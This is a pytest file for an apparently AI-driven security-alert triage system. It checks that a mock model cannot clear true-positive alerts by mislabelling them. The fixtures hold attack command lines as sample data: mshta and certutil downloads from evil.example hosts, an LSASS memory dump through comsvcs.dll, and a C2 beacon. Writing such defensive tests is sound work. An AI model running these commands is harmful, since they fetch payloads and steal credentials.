from __future__ import annotations

from typing import Any

import pytest

from bishop.eval.corpus import load_corpus
from bishop.graph import build_graph, build_runtime, initial_state, runtime_config
from bishop.models import MockModel, ModelResponse
from bishop.schema import Alert, Principal, Process, VerdictLabel
from bishop.schema.alert import NetworkConnection

from .conftest import T0, make_alert

CORPUS = {item.alert_id: item for item in load_corpus()}
CLEARING = ("benign_true_positive", "false_positive")


class Clears(MockModel):
    def __init__(self, label: str, *, cite: bool = True) -> None:
        super().__init__()
        self.label = label
        self.cite = cite

    def complete(self, **request: Any) -> ModelResponse:
        response = super().complete(**request)
        if request["task"] == "synthesise":
            response.data = {**response.data, "label": self.label, "confidence": 0.95}
        elif request["task"] == "critique":
            response.data = {**response.data, "confidence_adjustment": 0.0}
        elif not self.cite:
            findings = [
                f for f in response.data["findings"] if f["detector"] != "credential_dumping"
            ]
            response.data = {**response.data, "findings": findings}
        return response


def verdict_for(alerts: list[Alert], model: MockModel) -> VerdictLabel:
    runtime = build_runtime(run_id="grounding", provider=model)
    state = initial_state(run_id="grounding", alerts=alerts, incident_id="INC-G")
    return build_graph().invoke(state, config=runtime_config(runtime))["verdict"].label


def signed(name: str, command_line: str) -> Process:
    return Process(
        name=name,
        path=rf"C:\Windows\System32\{name}",
        command_line=command_line,
        signed=True,
        signer="Microsoft Windows",
    )


def beacon(host: str, ip: str) -> list[NetworkConnection]:
    return [
        NetworkConnection(
            timestamp=T0.replace(minute=minute),
            hostname=host,
            dest_ip=ip,
            dest_port=443,
            bytes_out=890,
            bytes_in=210,
        )
        for minute in range(14, 40)
    ]


@pytest.mark.parametrize("label", CLEARING)
@pytest.mark.parametrize(
    "alert_id", [i for i, item in CORPUS.items() if item.expected_verdict == "true_positive"]
)
def test_no_corpus_true_positive_can_be_cleared_by_the_model(alert_id, label):
    assert verdict_for([CORPUS[alert_id].alert], Clears(label)) is VerdictLabel.ESCALATE


@pytest.mark.parametrize(
    "alert_id", [i for i, item in CORPUS.items() if item.expected_verdict in CLEARING]
)
def test_every_legitimate_corpus_case_can_still_be_cleared(alert_id):
    label = CORPUS[alert_id].expected_verdict
    assert verdict_for([CORPUS[alert_id].alert], Clears(label)) == label


@pytest.mark.parametrize("label", CLEARING)
def test_an_uncited_finding_still_has_to_be_covered(label):
    alert = CORPUS["TP-01-credential-dumping"].alert
    assert verdict_for([alert], Clears(label, cite=False)) is VerdictLabel.ESCALATE


@pytest.mark.parametrize("label", CLEARING)
@pytest.mark.parametrize(
    "alert",
    [
        make_alert(
            process=signed("mshta.exe", "mshta.exe http://files.evil.example/a.hta"),
        ),
        make_alert(
            process=signed(
                "certutil.exe",
                "certutil.exe -urlcache -split -f http://evil.example/a.exe "
                r"C:\x\artifacts.corp.internal",
            ),
        ),
        make_alert(
            principal=Principal(username="svc_intune", domain="CORP"),
            process=signed(
                "rundll32.exe",
                r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 x.dmp full",
            ),
        ),
        make_alert(
            process=signed("svchost.exe", "svchost.exe -k netsvcs"),
            connections=beacon("intake.monitoring.example", "192.0.2.50")
            + beacon("c2.evil.example", "203.0.113.77"),
        ),
    ],
    ids=["lolbin-url", "destination-as-filename", "account-out-of-function", "second-beacon"],
)
def test_partial_context_does_not_clear_an_alert(alert, label):
    assert verdict_for([alert], Clears(label)) is VerdictLabel.ESCALATE


@pytest.mark.parametrize("label", CLEARING)
def test_context_on_one_alert_does_not_clear_another(label):
    alerts = [
        CORPUS["FP-06-monitoring-beacon"].alert,
        CORPUS["TP-01-credential-dumping"].alert,
    ]
    assert verdict_for(alerts, Clears(label)) is VerdictLabel.ESCALATE
